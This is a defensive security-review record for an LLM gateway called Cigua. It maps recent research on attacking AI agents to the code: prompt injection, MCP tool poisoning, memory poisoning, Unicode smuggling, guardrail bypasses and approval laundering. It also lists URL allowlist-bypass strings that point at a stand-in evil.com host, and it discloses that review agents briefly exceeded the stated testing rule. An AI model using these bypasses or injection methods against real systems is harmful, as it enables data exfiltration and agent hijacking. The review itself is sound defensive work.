# Session record: hardening review (2026-12-04)

## Requests

1. Review Cigua against attacks on LLM apps and agents, defenses and their
   bypasses, benchmarks, advisories in dependencies and protocols, and
   pitfalls of AI-generated Go, Rego and operator code, all published in the
   last 6 to 12 months. Map each finding to the code, write a manual review
   checklist, and spot-check it against the code, starting with the
   [security-critical code map](../security-critical-code.md). Fix nothing.
   Every claim needs a dated source. Run no exploit code; reproduce only
   with Cigua's own tests and fixtures.
2. Add the results to the docs.

## Recorded in

- [backlog.md](../backlog.md#hardening-review-2026-12-04): B144 to B210, one
  row per open gap. Each row names its spot-check id (S-…) from section 4.
- [threat-model.md](../threat-model.md): T189 to T200 as planned threats,
  and "Known gaps from the hardening review" for rows whose mitigation does
  not yet hold as written.
- [security-critical-code.md](../security-critical-code.md): "Open gaps
  against these invariants".
- [review-checklist.md](../review-checklist.md): new items. The full
  checklist is section 3 below.
- [expansion-plan.md](../expansion-plan.md#2-strict-security-baseline-sec-01sec-20)
  and an [ADR-0012 amendment](../adr/0012-expansion-security-baseline.md):
  SEC-21 to SEC-27, proposed.
- ADRs, proposed:
  - [ADR-0042](../adr/0042-authenticated-guard-edge.md): authenticated
    guard edge.
  - [ADR-0043](../adr/0043-policy-inputs-from-the-gateway.md): policy inputs
    from the gateway.
  - [ADR-0044](../adr/0044-session-identity.md): session identity.
  - [ADR-0045](../adr/0045-signed-policy-bundles.md): signed policy bundles.
  - [ADR-0046](../adr/0046-plugin-output-is-untrusted.md): plugin output is
    untrusted.
- "Known gaps" sections in ADR-0005, ADR-0010, ADR-0015 and ADR-0016.
- [roadmap.md](../roadmap.md) (Phase 14), `README.md` (status) and
  `CHANGELOG.md`.

No code was changed. The diffs in section 4 are suggestions, written before
any test. Each fix needs a test that fails first.

Date: 2026-12-04. Scope: research published December 2025 to December 2026 (newest first), mapped to Cigua at commit `100f972` (branch `main`, clean tree). The review changed no code.

## How this was done, and how much to trust each part

- **Docs read first:** `docs/architecture.md`, `docs/threat-model.md`, `docs/security-critical-code.md`, `docs/review-checklist.md`, ADR-0012 (SEC-01 to SEC-20, defined in `docs/expansion-plan.md` §2), ADR-0015, ADR-0016 (both amendments), `docs/backlog.md`, and the design rules in `thureon.skill`. Findings already in the backlog are cited by B-number, not reported again.
- **Research** was done by four research agents with web access. They fetched the primary sources. Not every link was re-opened afterwards. Where an agent could not open a source, the row says so. CVE and GHSA ids come from the Go vulnerability database, GitHub advisory APIs and OSV, as the agents read them. Some 2026 CVE numbers are six digits; that is how the databases list them.
- **Code spot-checks** were done by four read-only agents. Each failure is marked by how it was checked:
  - **V:** the cited lines were re-read and the failure holds.
  - **A:** reported by a review agent with file and line, and not re-read.
  - **P:** plausible, and needs a test or an e2e run to confirm.
- **Tests run:** only existing tests and tools (`go test`, `go test -race`, `make policy-test`, `go vet`, `helm template`, and pytest for the pickle scanner). All pass, so every failure here comes from reading the code.
- **One departure from the review's rules** (reproduce only with Cigua's own tests and fixtures): to confirm the URL-parsing and hash-collision cases, the flow agent copied a few Cigua functions into the session scratchpad and ran them there. This was local and offline, and no repo file was touched, but it goes beyond "only Cigua's own tests". Running pytest also refreshed `.pyc` files in the gitignored `plugins/pickle-scanner/__pycache__/`.
- No exploit code was run against anything.

## Summary

The deterministic design (flow control decided in Rego before detectors, fail-closed stores, inspect by default) holds up well against this year's research. Most of the new detector-bypass work (adaptive attacks, BRANCH, Prompt Overflow, agent swarms) argues for exactly this design. The weak points are not in the idea. They are where the guard decides **what it is looking at**:

- **Who** is calling: the ext_proc port is open to any pod, and `x-forwarded-client-cert` is trusted whenever it is present.
- **Which** server and session a call belongs to: both come from client headers.
- **What host** an argument points at: the URL tokenizer disagrees with RFC 3986 and WHATWG parsers.
- **Whether a reply was read at all:** lenient JSON falls back to raw text, SSE framing is not WHATWG, detector sampling and scanner skips read as clean.

These are the parser-differential and authorization-input classes that this year's advisories show again and again, in Envoy, gRPC, OPA-Envoy, the MCP SDKs, Claude Code's sandbox allowlist and Kyverno.

## 1. Top 10 new risks for Cigua (likelihood × impact)

| # | Risk | Likelihood | Impact | Evidence in Cigua | Research behind it |
|---|---|---|---|---|---|
| 1 | **The guard's ext_proc port can be driven by any pod.** There is no NetworkPolicy selects `cigua-guard`, the gRPC server has no credentials, and `x-forwarded-client-cert` is trusted whenever it is present. A pod can name any agent, get credentials minted for it (returned in the header mutation), spend its approvals and grants, and write false decision records. | High in any shared cluster | Critical | V: `cmd/cigua-guard/main.go:117`; `adapters/inbound/extproc/server.go:178`; `deploy/helm/cigua/templates/policies.yaml` (NetworkPolicies only for plugins, store, worker, broker); `adapters/inbound/guard/credentials.go:77-79` | A12 Man-in-the-Model (HiddenLayer, 2026-10-22); G24 OperTraitor (Unit 42, 2026-09-29) |
| 2 | **Flow control does not see provider-run tool results.** Anthropic `web_fetch`/`web_search`/`code_execution`/`mcp_tool_result` blocks and Responses `mcp_call`/`file_search_call` outputs arrive in the RESPONSE direction and are labelled `model`. A client tool call in the same response is decided against a clean session. Responses role-less input items come back labelled `user`, so in explained mode they *explain* attacker values. | High (hosted tools are now standard) | High: breaks the guarantee in ADR-0016 for these agents | V: `core/app/flow.go:110-125` (`ProvenanceOf`: RESPONSE → `ProvModel`, default → `ProvUser`); A: `adapters/inbound/guard/protocol.go:611`, `:349-353` | A41/D1 Agent Data Injection (2026-07-06); A45 web_fetch nested-link leak (2026-07-09); D3 compaction laundering (2026-11-24) |
| 3 | **Egress destinations are parsed differently from real clients.** `https://allowed.com,@evil.com/x` gives only `allowed.com`, while RFC 3986 and WHATWG resolve it to `evil.com`. Also missed: `https:\\evil.com`, `//evil.com/x`, bare `169.254.169.254/latest`, IDN hosts, and TLDs outside a list of about 30. | Medium–high (adaptive attackers look for exactly this) | High: bypasses the data rule (T141) | V: `core/app/flow.go:809-812` (`fields` splits on `,;'()[]{}<>`), `:1037-1055`; A: TLD list `:1060-1077` | D14 Claude Code allowlist bypass (2026-05-20); A47 GrafanaGhost `//host` (2026-04-07); D36 userinfo read as host (single post, 2026-10-18); G13 net/url differentials |
| 4 | **Policy inputs come from client headers.** `x-cigua-peer` names the MCP server that AgentPolicy matches. `x-cigua-session` lets a caller start a fresh session with no taint, no standing denial and a new grant budget. `x-cigua-route` picks the profile, mcpAuth and credential audience. With Envoy Gateway, a header set by an HTTPRoute filter may only be applied after ext_proc runs. | Medium | High | V: `extproc/server.go:175-187`, `guard/guard.go:452-455`, `guard/protocol.go:875`; A: `adapters/outbound/flowstore/provenance.go:139-141`, `core/app/grants.go:208`; P: `deploy/gateway/envoy-gateway/gateway.yaml:63` | G18 OPA-Envoy path differential CVE-2026-26205 (2026-02-18); V-Envoy `claim_to_headers` sanitizing fix in 1.40.0 (2026-10-13); A26 A2ABreak contextId binding (2026-09-09) |
| 5 | **A hostile upstream or MCP server can hide content or tool calls from the guard.** A reply that is lenient JSON (BOM, UTF-16, NaN, trailing bytes) falls back to raw text with no tool-call authorization. An SSE stream with a BOM or bare-CR line endings loses events. A JSON reply labelled `text/event-stream` is not read at all. Chat `custom` calls, `local_shell_call` and `computer_call` are never authorized. Multipart uploads are forwarded after raw-text inspection only. | Medium (MCP servers are third-party) | High | V: `guard/guard.go:266-283`; `guard/protocol.go:1038-1080`, `:361-363`, `:1330-1338`; A: `protocol.go:817-839` (uploads), `:589-682` (top-level JSON strings) | A12 Man-in-the-Model; A16 ToFu (2026-10-09); G15 Trail of Bits Go parser footguns (2025-06-17, older); MCP 2026-07-28 spec |
| 6 | **Detection reads less than the model does, and reports clean.** The ML plugin classifies at most 12 windows of 2,000 characters, so about 60% of a 64 KiB window is never classified. Normalization misses Hangul fillers, Armenian look-alikes and base64 inside compact JSON. An empty plugin reply counts as clean. libinjection-go 0.3.3 has a quadratic DoS and an XSS bypass, and five failures trip a plugin's degraded state for everyone. | High (padding is cheap) | Medium (chat path; flow control limits agent impact) | V: `plugins/ml-detectors/detector.py:135-136`, `:210-223`; A: `core/app/normalize.go:358`, `:430-444`, `:138-144`; `adapters/outbound/pluginrt/health.go:85-92` | A39 Prompt Overflow (2026-05-22); A35 Microsoft ASCII smuggling (2026-09-03); A42 BRANCH (2026-10-07); V GHSA-974q, GHSA-3xx6 (libinjection, 2026-10/11) |
| 7 | **The plugin channel is trusted too much.** gRPC to detectors is plaintext by default. Detection ids and scores are not validated. A detector's `redacted_content` is forwarded verbatim, so a hostile or impersonated detector can rewrite replies. The Python SDK reports spans in code points while the guard masks bytes, so redaction misses PII when non-ASCII text comes first. | Medium (span bug: high, with any non-ASCII text) | High | V: `pluginrt/detectors.go:36-42`, `:146`; `core/app/inspect.go:385-396`; `sdk/python/src/cigua_sdk/detector.py:121`; `contracts/proto/cigua/plugin/v1/plugin.proto` (`Span` has no unit); A: `inspect.go:338-351` | A12 Man-in-the-Model; T3 |
| 8 | **Supply-chain gates have bypasses that read as clean.** <br>Scanners:<ul><li>The pickle scanner records popped strings at STACK_GLOBAL, so a decoy `collections.OrderedDict` hides `os.system`.</li><li>Files over 2 GiB and unreadable zip members are skipped silently.</li><li>picklescan runs without `--strict` and misses 34 of 54 callables.</li><li>modelscan's skipped files are ignored.</li></ul>Admission:<ul><li>`admission.rego` admits a scan attestation that has no `passed` field.</li><li>`cigua admit` without `--require` admits.</li><li>Keyless subjects are rendered as an unanchored `subjectRegExp`.</li><li>The unpinned Kyverno chart vendors cosign 3.1.3 (GHSA-m887).</li></ul> | Medium–high | High (code execution at model load) | V: `plugins/pickle-scanner/scanner.py:179-181`, `:368-371`, `:398`; `plugins/upstream-scanners/wrap.py:30-58`; `policies/rego/cigua/admission.rego:15-41`; `adapters/outbound/kyverno/render.go:138`; `hack/e2e/phase3-admission.sh:59` | picklescan #79 (2026-10-13); modelscan issues #338–#388; GHSA-m887 (2026-12-03); G19 `not` on undefined; G23 unanchored matching |
| 9 | **Namespaced objects steer the whole fleet.** AgentPolicy, SecurityProfile, GatewayPolicy and AgentQuarantine are listed from every namespace. An AgentQuarantine labels pods in other namespaces. The operator can write ConfigMaps and patch pods cluster-wide. One invalid object freezes configuration updates for all guards. | Depends on tenancy (question Q1) | High | V: `adapters/inbound/k8s/guardconfig.go` (four `List` calls without `InNamespace`), `cmd/cigua-operator/main.go` (cache not scoped); A: `deploy/helm/cigua/files/role.yaml:7-64`, `k8s/quarantine.go:52,71` | G26 Kyverno confused deputy CVE-2026-22039 (2026-01-27); G27 Breaking the Bulkhead (NDSS 2026); G24 OperTraitor |
| 10 | **Small gaps let policy or approval intent slip.**<ul><li>An unknown `flow.mode` (for example `block`) silently turns flow control off on file-based deployments. The CRD enum refuses it on Kubernetes (section 4, correction).</li><li>Approver keys can act as any agent.</li><li>A token listed both as an application key and an approver key resolves to the approver.</li><li>The self-approval check never fires when keys are used.</li><li>The in-memory grant counter can be overspent.</li><li>Approval hashes collide for integers above 2^53 and for duplicate keys inside `arguments`.</li><li>SEC-10 bundle signing does not exist.</li></ul> | Medium | Medium–high | V: `policies/rego/cigua/flow.rego:13`, `:79-87`; `core/app/grants.go:110-125`, `:183-196`; `core/app/approvals.go:133`; A: `adapters/inbound/httpapi/auth.go:98-101`, `api.go:130-140`, `approvals.go:313` | D16 approval laundering (2026-09-30, 2026-10-15); D18 approval fatigue (Anthropic, 2026-03-25/08-07); G22 OPA bundle signing opt-in |

### Open questions for the maintainer

The relevance of these findings depends on intent. Backlog items that wait on an answer: Q1 B193, Q2 B191, Q3 B154, Q4 B190, Q5 B208. Q1, Q3, Q4 and Q5 were answered on 2026-12-07.

- **Q1. Tenancy:** are tenant teams meant to create AgentPolicy, SecurityProfile, GatewayPolicy or AgentQuarantine in their own namespaces? If only platform admins do, risk 9 drops to "RBAC hygiene". If tenants do, it is a privilege-escalation path.
  - *Answered 2026-12-07:* only platform admins create them. The operator reads them from the policy namespaces only (default: the release namespace), and its cache is scoped there ([ADR-0047](../adr/0047-policy-namespaces.md); B193 closed, the remainder is B217).
- **Q2. Production path:** is Envoy Gateway the main production path, or the standalone Envoy config? The standalone config sets identity headers with a `header_mutation` filter before ext_proc, which is correct. The Envoy Gateway example sets `x-cigua-route` with an HTTPRoute `RequestHeaderModifier`. Envoy normally applies route-level header changes in the router filter, after ext_proc. If Envoy Gateway translates the modifier that way, the guard sees the client's value. This needs one e2e run to settle.
- **Q3. Hosted tools:** should ADR-0016's guarantee cover provider-run tools (Anthropic server tools, Responses `mcp_call`/`web_search`)? These run at the provider, so data has already left before the guard sees the call. At most the guard can (a) taint the session for later calls and (b) refuse or flag hosted egress tools by policy. The docs should say which of these Cigua promises.
  - *Answered 2026-12-07:* both. Taint after a hosted tool returns (shipped 2026-12-06), and a request that offers a hosted egress tool is a `hosted` call that AgentPolicy and flow control decide; the first turn of an untainted session is not covered ([ADR-0016](../adr/0016-agent-information-flow-control.md) amendment 3; B154 closed).
- **Q4. Chart default:** is `guard.identityHeader: x-cigua-agent` on by default deliberately? T9 says to enable it only when the gateway overwrites the header.
  - *Answered 2026-12-07:* no. The chart default is now empty; setting it needs a gateway that overwrites the header (Envoy 1.40.0 or later). B190 closed.
- **Q5. Encrypted reasoning items:** should Cigua bind encrypted reasoning items (`encrypted_content` / thinking signatures) to model and session? Research A38 shows they can be replayed into another model. That is a provider issue, but a gateway is the only place a deployment could enforce the binding.
  - *Answered 2026-12-07:* bind and flag. The guard records the encrypted items it sees per agent, session and model, and a request carrying one it did not issue there gets a finding; blocking is opt-in (B208, in progress).

## 2. Research findings mapped to Cigua

**Status values:**
- **Covered:** a control and a test exist.
- **Partly:** a control exists but it has a gap, or the gap is documented as a residual risk.
- **Not covered:** no control in Cigua today.
- **N/A:** outside the guard's reach.

**Solidity values:**
- **PR:** peer-reviewed
- **pre:** arXiv or ePrint preprint
- **adv:** advisory with a CVE or GHSA
- **lab:** vendor or lab blog with a reproduction
- **post:** single unverified post
- **std:** standards body or government document
- **docs:** official documentation

"(n/o)" means the agent could not open the primary source. Each claim appears once. Where several sources say the same thing, the earliest primary source is cited.

### 2.1 Attacks on LLM apps and agents

| ID | Finding | Source, date | Solid | Where it applies in Cigua | Status | Evidence |
|---|---|---|---|---|---|---|
| A01 | Earn-then-exploit: a site gives several rounds of real help, then injects (71–86% success on coding agents) | arXiv 2611.00725, 2026-10-31 | pre | Multi-turn: session assessment (ADR-0036) and flow control | Partly | Flow control holds data-carrying calls; there is no multi-turn Bench suite (B26) |
| A02 | CARI: instructions hidden in diagnostic and error output of peer components (94.8%) | arXiv 2610.38799, 2026-10-28 | pre | Tool results and error bodies | Partly | Non-2xx bodies and JSON-RPC errors are inspected (`extproc/server.go:145-156`); lenient replies fall back to raw text (S-PAR-1) |
| A03 | Self-spreading injection through Copilot for Word output | enklypesalt.com, 2026-07-28 | lab | Response inspection | Partly | Responses are inspected; no test for output that carries an injection onward |
| A04 | Agentjacking: anyone with a public Sentry DSN plants an npx command that reaches agents through the Sentry MCP server | CSA note on Tenet research, 2026-06 (Tenet primary n/o) | lab | MCP results are untrusted; shell tool calls | Partly | Tainted shell arguments are held (`TestFlowControlHoldsWhenDetectionMisses`), but only if the shell tool is classed privileged or left unclassified |
| A05 | GitInject: config files from unmerged PRs are loaded as operator-level instructions | arXiv 2606.09935, 2026-06-07 | pre | `ProvenanceOf` trusts `role: system` | Not covered | `flow.go:117-118`: system text is trusted and explains values whatever its origin |
| A06 | Comment and Control: hijacked CI agents leak keys through comments and git pushes to allowlisted github.com, base64-encoded | ACM CCS 2026 (oddguan.com, 2026-04-15) | PR | Egress allowlist side channel | Partly | Documented residual "side channels inside the allowlist" (ADR-0016 amendment 1); B142 |
| A07 | 15.3K indirect injections in the wild; about 70% in HTML that never renders | arXiv 2604.27202, 2026-04-29 | pre | Inspect by default | Covered | Every string is inspected, HTML comments included (ADR-0015 §1) |
| A08 | PleaseFix: calendar invite leads to browser-agent hijack; `view-source:file://` gets past scheme blocks | Zenity, 2026-03-03 | lab | Egress scheme handling | Partly | URL-like tokens with an unknown scheme are never allowlisted (`flow.go:1007-1009`); scheme-relative URLs are missed (S-IFC-3) |
| A09 | Gemini calendar injection worded like a user request beats the classifier; data leaks through a write tool | Miggo, 2026-01-19 | lab | `write`-class tools are not checked by flow control | Partly | ADR-0016 holds only privileged and egress calls; calendar side channels are listed in B142 |
| A10 | HashJack: instructions in a URL fragment | Cato CTRL, 2025-11-25 (older; n/o) | lab | Prompt text | Partly | Inspected as text; no fragment handling needed at the gateway |
| A11 | Cursor injection-to-RCE CVEs (CVE-2026-22708, -26268, -50548/50549) | NVD and Cato, 2026-01 to 07 | adv | Client side; tool calls that write `.git` hooks or config | Not covered | No built-in rule for writes to `.git/hooks` or agent config files |
| A12 | Man-in-the-Model: a compromised LLM gateway forges tool calls and scrubs history | HiddenLayer, 2026-10-22 | lab | Cigua is that gateway; plugin content forwarded verbatim | Not covered | Open ext_proc port (S-ID-1); `redacted_content` forwarded verbatim (S-PLG-2) |
| A13 | First seen in the wild: attempt to plant hidden tool definitions on an MCP honeypot; AI exploit attempts up 9x | AWS MadPot, 2026-12-03 | lab | Tool-definition integrity | Partly | Tool definitions are inspected and taint values (T186); no pinning of approved definitions |
| A14 | mcpvenom: MCP tool poisoning across 12 frameworks (22.9%); a regex scanner caught 20/45 | AISec '26 (arXiv 2611.03555), 2026-11-02 | PR | Tool-definition inspection | Partly | As A13 |
| A15 | ETUDE: a rug pull in tool code, invisible to the model (97.6%) | arXiv 2611.01976, 2026-11-01 | pre | MCP server supply chain | Not covered | Only OSV matching on launch commands (CG-POS-012); no runtime version pinning |
| A16 | ToFu: orchestrators run tool calls the model only "quoted"; 343 vulnerable tools on 118 servers | arXiv 2610.13651, 2026-10-09 | pre | Authorization at execution time | Partly | Covered when the MCP `tools/call` passes through the guard; not when it runs in-process |
| A17 | MCP Python SDK OAuth mix-up: a malicious server names its own issuer | GHSA-qx49-fqc8-xw99, 2026-09-28 | adv | Guard as MCP resource server | Covered | `iss` matched exactly, keys only from inline JWKS (`mcpauth.go`, `TestMCPTokenVerification`) |
| A18 | Skill frontmatter pre-authorizes Bash; payload-less skills reach 0% scanner detection; LLM-judge scanners evaded up to 97% | HiddenLayer 2026-07-09; arXiv 2605.14460; AIWild 2026 | lab, pre | agent-config-scanner | Partly | Gaps found: 5-match cap, decoys in backticks, VS/U+3164 splits, `npx.cmd` (S-PLG-6) |
| A19 | Unicode TAG characters hide payloads in MCP metadata; 0 of 8 clients forced re-approval (also D20) | arXiv 2607.05744, 2026-07-07 | pre | Normalizer; tool-definition pinning | Partly | Tags are decoded (`normalize.go:312-329`); no pinning or re-approval |
| A20 | ShareLock: a payload split across several tools with Shamir shares | arXiv 2606.27027, 2026-06-25 | pre | Tool-set inspection | Partly | `tools/list` is inspected as one result; no diff of tool sets between calls |
| A21 | WebMCP tool-surface poisoning; `readOnlyHint` steers tool choice | arXiv 2606.06387, 2026-06-04 | pre | Annotations | Covered | Classes come from AgentPolicy, never from annotations (`flow.go:586-594`) |
| A22 | 40.55% of 7,973 remote MCP servers expose tools with no auth; 96.6% DCR flaws | arXiv 2605.22333, 2026-05-21 | pre | MCP OAuth enforcement point | Covered (opt-in) | T134 |
| A23 | MCP-ITP: an unused tool's metadata steers use of a privileged tool (84.2%) | arXiv 2601.07395, 2026-01-12 | pre | Tool-definition taint | Partly | Values from tool definitions taint arguments (T186); induced values that never appear verbatim are missed |
| A24 | MCP sampling abuse (quota theft, persistent instructions, hidden calls) | Unit 42, 2025-12-05; arXiv 2601.17549 | lab, pre | Server-initiated requests | Partly | Inspected as TOOL_RESULT (`protocol.go:978-993`); the 2026-07-28 spec moves them inside results (D42) |
| A25 | SECCARD: A2A Agent Card fields steer which agent is picked | arXiv 2611.18887, 2026-11-13 | pre | A2A discovery | Partly | Card JSON is inspected as a reply; no card validation |
| A26 | A2ABreak: unprotected contextId, lost identity across hops | arXiv 2609.10871, 2026-09-09 | pre | A2A session binding | Not covered | contextId and taskId are not bound to the caller |
| A27 | A2A Java SDK: open task store (CVE-2026-111764) | GitLab advisory DB, 2026 | adv | Dependency? | N/A | Not a dependency |
| A28 | A2A agent session smuggling | Unit 42, 2025-10-31 (older) | lab | A2A messages are untrusted | Covered | `ProvenanceOf`: A2A is untrusted (`flow.go:116`) |
| A29 | Sleeper memory poisoning: memories written up to 99.8% of the time, then drive actions 60–89% | arXiv 2605.15338, 2026-05-14 | pre | Memory-write tools; cross-session taint | Not covered | Taint is per session for 30 minutes; no memory-write class |
| A30 | Zombie Agents: control across sessions through self-evolving memory | ICLR 2026 (n/o) | PR | Same as A29 | Not covered | — |
| A31 | Framework memory and serialization CVEs (LangGraph checkpointer RCE and others) | Check Point, 2026-06-11 and 2026-08-06 | lab | Agent frameworks | N/A | Outside the gateway |
| A32 | Translating a request changes the verdicts of 19 agent guards | AIWILD 2026 (arXiv 2610.22244) | PR | Detectors | Partly | Opt-in translation pass (ADR-0032, T149) |
| A33 | Concurrent background audio injection (69.1% on Gemini 3 Pro) | arXiv 2607.28165, 2026-07-30 | pre | ASR extractor | Not covered | ASR transcribes the foreground; no test with mixed audio |
| A34 | Payload carried as float arrays in structured tool output | FAGEN@ICML 2026 (arXiv 2606.08403) | PR | Detectors are text only | Not covered | Residual to document |
| A35 | Invisible Unicode: tool use raises compliance; TAG characters used at scale in phishing | arXiv 2603.00164, 2026-02-26; Microsoft, 2026-09-03 | pre, lab | Normalizer | Partly | Tags, VS and zero-width handled; Hangul fillers, U+206A–206F and U+FFF9–FFFB are not (S-NRM-1) |
| A36 | PDF glyph remapping: extracted text differs from the rendered page | IACR ePrint 2026/278, 2026-02-16 | pre | doc-extractor (Tika text) | Not covered | No OCR cross-check for PDFs |
| A37 | AdaLCPI: an injection rebuilt from fragments in several tool outputs (61.4%) | arXiv 2609.36576, 2026-09-29 | pre | Session aggregation | Partly | Session assessment uses scores, not text |
| A38 | Encrypted reasoning traces can be replayed into another model | arXiv 2608.09867, 2026-08 | pre | Opaque client-held state | Not covered | See Q5 |
| A39 | Prompt Overflow: guardrails that truncate or segment miss fragments the model reads | arXiv 2605.23196, 2026-05-22 | pre | ml-detectors sampling | Not covered | `detector.py:135-136`, `:210-223` (S-NRM-4); contradicts T129 in practice |
| A40 | Forged chat-template role markers in tool output (5% to 32–52%; 33/67 tokenizers treat tool tokens as special) | ChatInject, ICLR 2026; arXiv 2609.35932; ICML 2026 | PR, pre | Tool-result text | Partly | Structural role trust is never raised (threat model, Phase 11 review); marker text is not neutralized or flagged |
| A41 | Agent Data Injection: forged structure and spoofed provenance get past plan-then-execute (40.7%), Progent, CaMeL normal (23.1%) and Prompt Guard 2 (50%); CaMeL strict reaches 0% (also D1) | arXiv 2607.05120, 2026-07-06 | pre | ADR-0016 taint mode | Partly | Explained mode is closer to CaMeL strict; taint mode passes values that also occur legitimately |
| A42 | BRANCH bypasses 6 guardrail stacks 100% and transfers to 29; TokenBreak (older) | arXiv 2610.10742, 2026-10-07; arXiv 2506.07948 | pre | OR-ensembles of detectors | Partly | Detectors are advisory for agent actions; the chat path still depends on them |
| A43 | Target rebinding: content imitates the guard's prompt so it judges a decoy | arXiv 2610.31695, 2026-10-20 | pre | LLM-judge plugins (cloud guardrails) | Partly | Classifiers mostly; cloud adapters are opt-in (ADR-0037) |
| A44 | Claude Code Auto Mode chain built from steps that each look benign | Embrace The Red (n/o), CSA, 2026-08-26 | lab | Judging one call at a time | Partly | Each decision is per call; no sequence policy |
| A45 | `web_fetch` follows links on fetched pages; data leaks letter by letter in URL paths | ayush.digital, 2026-07-09 | lab | Provider-run tools | Not covered | `ProvenanceOf` (S-IFC-1) |
| A46 | Exfiltration through pre-approved hosts (CVE-2026-54316, huggingface.co); Cowork uploads with the attacker's key (also D13) | GitLab advisory 2026-06-17; PromptArmor 2026-01-14 (n/o) | adv, lab | Host-level allowlist, ports ignored | Partly | `exfil.go:584-596` matches host only; credential routes strip agent keys (helps against D12) |
| A47 | GrafanaGhost: a protocol-relative `//attacker` URL passes a "starts with /" check | Noma via SecurityWeek, 2026-04-07 (n/o) | lab | Egress parsing | Not covered | `//evil.com/x` yields no destination (S-IFC-3) |
| A48 | Roo Code: the auto-approve parser and bash disagree | CVE-2026-63108 and others (n/o) | adv | `ParseInstalls` (CG-CODE-002/003) | Partly | Regex-based; not used for approvals |
| A49 | OWASP Top 10 for LLM Apps 2026: Excessive Agency rises to #3, Hidden Context Exposure (#8), Agent Control Standard v0.1 | genai.owasp.org, 2026-08-03 | std | `catalog/detections.yaml` mapping | Not covered | Catalog maps to `LLM0x:2025` (47 entries) |
| A50 | MITRE ATLAS 2026: AML.T0110 Agent Tool Poisoning, T0118, T0129, T0143 and others | atlas-data CHANGELOG, 2026-01-30 to 2026-11-27 | std | Catalog ATLAS ids | Not covered | No T0110 in the catalog |

### 2.2 Defenses, bypasses, benchmarks and guidance

| ID | Finding | Source, date | Solid | Bearing on Cigua | Status | Evidence |
|---|---|---|---|---|---|---|
| D02 | Per-agent CaMeL does not compose: the orchestrator's message reaches the child agent as user text | arXiv 2610.05640, 2026-10-05 | pre | Sub-agent provenance | Partly | `parent_session` is optional; the proxy takes the parent from the same identity only (B139, T187) |
| D03 | Context compaction turns attacker data into a "user" message (91% allowed) | arXiv 2611.32194, 2026-11-24 | pre | Explained mode trusts user-role text without authenticating it | Not covered | `ProvenanceOf` default is `ProvUser` |
| D04 | Branch steering against plan-first computer-use agents | arXiv 2601.09923, 2026-01-14 | pre | Plan binding | Partly | ADR-0016 amendment 2 says there is no control-flow integrity |
| D05 | LLMbda calculus: noninterference proof; implicit-flow and retry leaks in CaMeL | arXiv 2602.20064, 2026-02-23 | pre | No formal argument for hash IFC | Partly | Residual, not stated in the ADR |
| D06 | AgentPI SoK: parameter manipulation and branch divergence survive execution-level defenses | arXiv 2602.10453, 2026-02-11 | pre | Taint mode covers verbatim values only | Partly | B141 |
| D07 | Conflux: control influence is still formally open | arXiv 2611.08768, 2026-11-05 | pre | Confirms the gap Cigua states | Partly | ADR-0016 amendment 2 |
| D08 | FLOWSEAL: splitting across channels defeats session-level tracking | arXiv 2609.14003, 2026-09-12 | pre | Per-session state | Not covered | — |
| D09 | Influence through reasoning leaves no verbatim trace (NeuroTaint vs FIDES) | arXiv 2604.23374, 2026-04-25 | pre | Hash taint | Partly | B141 documents computed values |
| D10 | Framing Gap: reframed leaks and ROT13 beat guards; a closed allowlist reaches 0% | arXiv 2608.27092, 2026-08-27 | pre | Supports the allowlist | Partly | Arguments are decoded for percent, base64 and hex; not ROT13 |
| D11 | Silent egress through URL previews (P=0.89); sharding beats DLP | arXiv 2602.22450, 2026-02-25 | pre | Rendered-link exfiltration | Partly | CG-EXF-001; previews are client-side |
| D12 | Claudy Day: upload to an allowlisted API with the attacker's key | Oasis, 2026-03-18 | lab | Credential binding | Partly | Credential routes strip the agent's keys (§5 of the critical-code map), except Cookie and APIM keys, and nothing is stripped on body-less requests (S-CRED-1) |
| D14 | Allowlist parser differential (`\x00`, `endsWith`); empty list meant no enforcement | oddguan.com 2026-05-20; GHSA-9gqj (CVE-2025-66479) | post, adv | Egress parsing | Partly | NUL is refused by `url.Parse`; comma and semicolon userinfo bypass (S-IFC-3) |
| D15 | DNS outside the egress allowlist (CVE-2026-12039) | OSV, 2026-06-18 | adv | Containment NetworkPolicy and Tetragon | Not covered | The tool-level rule cannot see DNS; containment allows DNS |
| D16 | Approval laundering; arguments changed after approval in 4 of 8 runtimes; approval flooding still works 45–60% of the time | arXiv 2609.38983, 2026-09-30; arXiv 2610.21063, 2026-10-15 | pre | Exact-argument approval (T15) | Partly | Bound to the canonical hash, cap of 100 pending, denial stands (T182); hash collisions (S-IFC-6) |
| D17 | A permission reply can rewrite policy | arXiv 2611.32195, 2026-11-24 | pre | Approval channel | Covered | An approval decides one call; policy comes only through CRDs and RBAC |
| D18 | Users accept 93–97% of prompts; humans catch 13.6% of dangerous commands | Anthropic engineering, 2026-03-25 and 2026-08-07 | lab | Held calls released by humans | Partly | Recommend `strict` for privileged tools; T182 |
| D19 | Memory launders authority (45.4%); defenses miss memory writes | arXiv 2609.01836 (NeurIPS'26 workshop); arXiv 2606.04329 | PR, pre | Cross-session provenance | Not covered | Same as A29 |
| D21 | GRAFT: optimized tool descriptions steer arguments and evade 5 filters | arXiv 2611.27041, 2026-11-20 | pre | Tool definitions taint but do not set the untrusted bit | Partly | T186 |
| D22 | Dormant trigger payloads (43–83%) | arXiv 2609.22510, 2026-09-18 | pre | The 30-minute taint window | Not covered | ADR-0016 amendment 1 |
| D23 | The Attacker Moves Second: 12 defenses broken, most above 90% | arXiv 2510.09023, 2025-10-10 (older) | pre | Supports deterministic enforcement | Partly | Chat path relies on detectors |
| D24 | Agent-swarm attackers reach models that resist humans | DeepMind arXiv 2611.11861, 2026-11-09 | pre | Adaptive evaluation | Partly | B142 |
| D25 | CapLite: writes only with user-stated arguments; 0 of 13,935 attacks succeed at 29% utility | arXiv 2611.17115, 2026-11-12 | pre | Supports explained mode; shows its utility ceiling | Covered (design) | `flow.match: explained` |
| D26 | IntentFlow: provenance-only mediation passes trusted-but-wrong values | ICAART 2027 (arXiv 2611.30745) | PR | Taint mode | Partly | Explained mode holds tool-derived values |
| D27 | PACT: argument-level provenance at 38–46% utility (oracle labels) | arXiv 2605.11039, 2026-05-11 | pre | Supports per-argument checks | Covered (design) | — |
| D28 | AttriGuard: counterfactual attribution of each call | USENIX Security 2026 | PR | Complementary check | N/A | — |
| D29 | FIDES shipping in Microsoft Agent Framework; open questions on MCP default trust and compaction | GitHub discussion #5624, 2026-05-04 | lab | Same design choices | Partly | Cigua defaults MCP results to untrusted (good); compaction is open (D03) |
| D30 | Compile-then-execute web agents (0% ASR on WASP) | arXiv 2611.06039, 2026-11-04 | pre | Plan binding | Partly | Plans are optional (17.6) |
